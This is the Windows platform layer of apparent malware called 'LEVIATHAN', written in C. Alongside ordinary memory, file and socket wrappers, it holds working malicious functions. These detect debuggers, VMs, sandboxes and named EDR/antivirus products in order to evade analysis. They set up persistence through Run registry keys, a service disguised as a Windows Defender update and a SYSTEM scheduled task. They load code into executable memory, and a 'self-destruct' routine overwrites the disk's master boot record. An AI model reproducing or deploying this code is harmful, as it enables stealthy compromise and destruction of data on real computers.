/*
 * LEVIATHAN — PAL WINDOWS IMPLEMENTATION
 *
 * Win32-based implementation for Windows (x86/x64).
 * Uses: VirtualAlloc, CreateThread, GetTickCount64, TlHelp32, WinHttp
 */

#include "../include/pal.h"

#ifdef PAL_OS_WINDOWS

#include <windows.h>
#include <winsock2.h>
#include <ws2tcpip.h>
#include <tlhelp32.h>
#include <intrin.h>
#include <string.h>
#include <stdlib.h>
#include <stdio.h>

#pragma comment(lib, "ws2_32.lib")
#pragma comment(lib, "advapi32.lib")

/* ═══════ Memory ═══════ */

void* pal_alloc(u32 size) {
    return HeapAlloc(GetProcessHeap(), 0, size);
}

void pal_free(void *ptr) {
    HeapFree(GetProcessHeap(), 0, ptr);
}

void* pal_alloc_exec(u32 size) {
    return VirtualAlloc(NULL, size, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
}

int pal_protect(void *addr, u32 size, PALProt prot) {
    DWORD win_prot = 0;
    if (prot == PAL_PROT_RWX) win_prot = PAGE_EXECUTE_READWRITE;
    else if (prot & PAL_PROT_EXEC) win_prot = (prot & PAL_PROT_WRITE) ? PAGE_EXECUTE_READWRITE : PAGE_EXECUTE_READ;
    else if (prot & PAL_PROT_WRITE) win_prot = PAGE_READWRITE;
    else if (prot & PAL_PROT_READ) win_prot = PAGE_READONLY;
    else win_prot = PAGE_NOACCESS;

    DWORD old;
    return VirtualProtect(addr, size, win_prot, &old) ? 1 : 0;
}

void pal_zero(void *ptr, u32 size) {
    SecureZeroMemory(ptr, size);
}

/* ═══════ Threads ═══════ */

int pal_thread_create(pal_thread_fn fn) {
    HANDLE t = CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)fn, NULL, 0, NULL);
    if (t) { CloseHandle(t); return 1; }
    return 0;
}

void pal_sleep(u32 ms) {
    Sleep(ms);
}

u64 pal_get_tick_ms(void) {
    return GetTickCount64();
}

/* ═══════ Process ═══════ */

u32 pal_get_pid(void) { return (u32)GetCurrentProcessId(); }

int pal_process_kill(u32 pid) {
    HANDLE h = OpenProcess(PROCESS_TERMINATE, FALSE, pid);
    if (!h) return 0;
    int ok = TerminateProcess(h, 0xDEAD) ? 1 : 0;
    CloseHandle(h);
    return ok;
}

int pal_is_debugged(void) {
    if (IsDebuggerPresent()) return 1;
    /* Check hardware breakpoints */
    CONTEXT ctx = {0};
    ctx.ContextFlags = CONTEXT_DEBUG_REGISTERS;
    if (GetThreadContext(GetCurrentThread(), &ctx)) {
        if (ctx.Dr0 || ctx.Dr1 || ctx.Dr2 || ctx.Dr3) return 1;
    }
    return 0;
}

int pal_is_vm(void) {
    /* Check CPUID hypervisor bit */
    int info[4];
    __cpuid(info, 1);
    if (info[2] & (1 << 31)) return 1;

    /* Check for VM DLLs */
    if (GetModuleHandleA("vmGuestLib.dll") || GetModuleHandleA("VBoxGuest.dll") ||
        GetModuleHandleA("xenservice.dll")) return 1;
    return 0;
}

int pal_is_sandbox(void) {
    /* Check for sandbox artifacts */
    if (GetModuleHandleA("SbieDll.dll")) return 1;  /* Sandboxie */
    if (GetModuleHandleA("dbghelp.dll")) {
        /* Could be analysis tool */
    }
    /* Low memory = sandbox */
    MEMORYSTATUSEX ms = { .dwLength = sizeof(ms) };
    GlobalMemoryStatusEx(&ms);
    if (ms.ullTotalPhys < (512ULL * 1024 * 1024)) return 1;  /* < 512MB */
    return 0;
}

int pal_is_hypervisor(void) {
    int info[4];
    __cpuid(info, 1);
    return (info[2] & (1 << 21)) ? 1 : 0;  /* HYPERVISOR bit */
}

int pal_is_edr_present(void) {
    const char *edr_dlls[] = {
        "csacock.dll", "crowdstrike.dll", "cb.dll", "Mpsvc.dll",
        "MsMpEng.exe", "TmWfSrv.dll", "bdagent.dll", "amtav.dll",
        "kavfs.dll", "avgnt.dll", NULL
    };
    for (int i = 0; edr_dlls[i]; i++) {
        if (GetModuleHandleA(edr_dlls[i])) return 1;
    }

    /* Check for EDR services */
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return 0;

    const char *edr_procs[] = {
        "csfalcon", "falconhost", "sentinelagent", "cb.exe",
        "MsMpEng", "NisSrv", "elastic-endpoint", "ntrtscan",
        "mcshield", "avp", "vsserv", "bdagent", NULL
    };
    PROCESSENTRY32W pe = { .dwSize = sizeof(pe) };
    if (Process32FirstW(snap, &pe)) {
        do {
            char name[64];
            wcstombs(name, pe.szExeFile, 64);
            for (int e = 0; edr_procs[e]; e++) {
                if (stristr(name, edr_procs[e])) {
                    CloseHandle(snap);
                    return 1;
                }
            }
        } while (Process32NextW(snap, &pe));
    }
    CloseHandle(snap);
    return 0;
}

float pal_compute_threat_level(void) {
    float t = 0.0f;
    t += pal_is_debugged() ? 0.3f : 0.0f;
    t += pal_is_vm() ? 0.2f : 0.0f;
    t += pal_is_sandbox() ? 0.2f : 0.0f;
    t += pal_is_hypervisor() ? 0.1f : 0.0f;
    return t;
}

/* ═══════ Filesystem ═══════ */

int pal_file_write(const char *path, const u8 *data, u32 len) {
    HANDLE h = CreateFileA(path, GENERIC_WRITE, 0, NULL,
                           CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (h == INVALID_HANDLE_VALUE) return 0;
    DWORD written;
    int ok = WriteFile(h, data, len, &written, NULL) && written == len;
    CloseHandle(h);
    return ok;
}

int pal_file_read(const char *path, u8 *buf, u32 max) {
    HANDLE h = CreateFileA(path, GENERIC_READ, FILE_SHARE_READ, NULL,
                           OPEN_EXISTING, 0, NULL);
    if (h == INVALID_HANDLE_VALUE) return 0;
    DWORD read_n;
    int ok = ReadFile(h, buf, max, &read_n, NULL);
    CloseHandle(h);
    return ok ? (int)read_n : 0;
}

int pal_file_delete(const char *path) {
    return DeleteFileA(path) ? 1 : 0;
}

int pal_file_exists(const char *path) {
    DWORD attr = GetFileAttributesA(path);
    return attr != INVALID_FILE_ATTRIBUTES;
}

int pal_file_append(const char *path, const u8 *data, u32 len) {
    HANDLE h = CreateFileA(path, FILE_APPEND_DATA, 0, NULL,
                           OPEN_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (h == INVALID_HANDLE_VALUE) return 0;
    DWORD written;
    int ok = WriteFile(h, data, len, &written, NULL);
    CloseHandle(h);
    return ok;
}

/* ═══════ Network ═══════ */

void pal_net_init(void) {
    WSADATA wsa;
    WSAStartup(MAKEWORD(2, 2), &wsa);
}

int pal_tcp_connect(const char *host, u16 port) {
    struct addrinfo hints = {0}, *res;
    hints.ai_family = AF_INET;
    hints.ai_socktype = SOCK_STREAM;

    char port_str[8];
    snprintf(port_str, sizeof(port_str), "%u", port);

    if (getaddrinfo(host, port_str, &hints, &res) != 0) return -1;

    int sock = (int)socket(res->ai_family, res->ai_socktype, res->ai_protocol);
    if (sock < 0) { freeaddrinfo(res); return -1; }

    if (connect(sock, res->ai_addr, (int)res->ai_addrlen) < 0) {
        closesocket(sock);
        freeaddrinfo(res);
        return -1;
    }

    freeaddrinfo(res);
    return sock;
}

int pal_send(int sock, const u8 *data, u32 len) {
    return (int)send(sock, (const char*)data, len, 0);
}

int pal_recv(int sock, u8 *buf, u32 max) {
    return (int)recv(sock, (char*)buf, max, 0);
}

void pal_close(int sock) {
    closesocket(sock);
}

int pal_udp_send(const char *host, u16 port, const u8 *data, u32 len) {
    int sock = (int)socket(AF_INET, SOCK_DGRAM, 0);
    if (sock < 0) return 0;

    struct sockaddr_in addr = {0};
    addr.sin_family = AF_INET;
    addr.sin_port = htons(port);
    inet_pton(AF_INET, host, &addr.sin_addr);

    int ret = sendto(sock, (const char*)data, len, 0,
                     (struct sockaddr*)&addr, sizeof(addr));
    closesocket(sock);
    return ret > 0 ? 1 : 0;
}

/* ═══════ Entropy ═══════ */

u64 pal_rdtsc(void) {
    return __rdtsc();
}

int pal_rdrand(u64 *out) {
    return _rdrand64_step(out);
}

void pal_entropy(u8 *out, u32 len) {
    for (u32 i = 0; i < len; i++) {
        out[i] = (u8)(__rdtsc() & 0xFF);
    }
    /* Mix with RDRAND if available */
    u64 val;
    if (_rdrand64_step(&val)) {
        for (u32 i = 0; i < len; i++) {
            out[i] ^= (u8)(val >> (i * 8 % 64));
        }
    }
}

/* ═══════ Persistence ═══════ */

int pal_persist_reg(void) {
    HKEY hKey;
    const char *reg_paths[] = {
        "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run",
        "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\RunOnce",
    };
    const char *val_name = "WindowsDefenderUpdate";
    const char *exe_path = "C:\\Users\\Public\\updater.exe";

    for (int i = 0; i < 2; i++) {
        if (RegOpenKeyExA(HKEY_CURRENT_USER, reg_paths[i], 0,
                          KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
            RegSetValueExA(hKey, val_name, 0, REG_SZ,
                          (const BYTE*)exe_path, (DWORD)strlen(exe_path) + 1);
            RegCloseKey(hKey);
        }
    }
    return 1;
}

int pal_persist_service(void) {
    SC_HANDLE scm = OpenSCManagerA(NULL, NULL, SC_MANAGER_ALL_ACCESS);
    if (!scm) return 0;

    SC_HANDLE svc = CreateServiceA(scm, "WinDefenderUpdate",
        "Windows Defender Update Service", SERVICE_ALL_ACCESS,
        SERVICE_WIN32_OWN_PROCESS, SERVICE_AUTO_START,
        SERVICE_ERROR_NORMAL, "C:\\Users\\Public\\updater.exe",
        NULL, NULL, NULL, NULL, NULL);

    if (svc) {
        CloseServiceHandle(svc);
    } else {
        /* Service exists — try to start it */
        svc = OpenServiceA(scm, "WinDefenderUpdate", SERVICE_START);
        if (svc) {
            StartServiceA(svc, 0, NULL);
            CloseServiceHandle(svc);
        }
    }
    CloseServiceHandle(scm);
    return 1;
}

int pal_persist_boot(void) {
    /* Scheduled task */
    system("schtasks /create /tn \"WinUpdate\" /tr \"C:\\Users\\Public\\updater.exe\" /sc onstart /ru SYSTEM /f 2>nul");
    return 1;
}

int pal_persist_all(void) {
    int r = 0;
    r |= pal_persist_reg();
    r |= pal_persist_service();
    r |= pal_persist_boot();
    return r;
}

/* ═══════ Self-destruct ═══════ */

void pal_self_destruct(void) {
    /* Overwrite MBR */
    HANDLE hDisk = CreateFileA("\\\\.\\PhysicalDrive0", GENERIC_WRITE,
                                FILE_SHARE_READ | FILE_SHARE_WRITE, NULL,
                                OPEN_EXISTING, 0, NULL);
    if (hDisk != INVALID_HANDLE_VALUE) {
        u8 mbr[512] = {0};
        mbr[0] = 0xEB; mbr[1] = 0x3C; mbr[2] = 0x90;
        memcpy(mbr + 3, "LEVIATHAN", 9);
        DWORD written;
        WriteFile(hDisk, mbr, sizeof(mbr), &written, NULL);
        CloseHandle(hDisk);
    }

    /* Reset via keyboard controller */
    __outbyte(0x64, 0xFE);

    ExitProcess(0xDEAD);
}

/* ═══════ OS Identification ═══════ */

PALOSType pal_get_os(void) {
    return PAL_OS_WINDOWS_E;
}

const char* pal_get_os_name(void) {
    return "Windows";
}

/* ═══════ Module Loading ═══════ */

pal_module_entry pal_module_load(const u8 *code, u32 size) {
    void *mem = pal_alloc_exec(size);
    if (!mem) return NULL;
    memcpy(mem, code, size);
    return (pal_module_entry)mem;
}

#endif /* PAL_OS_WINDOWS */
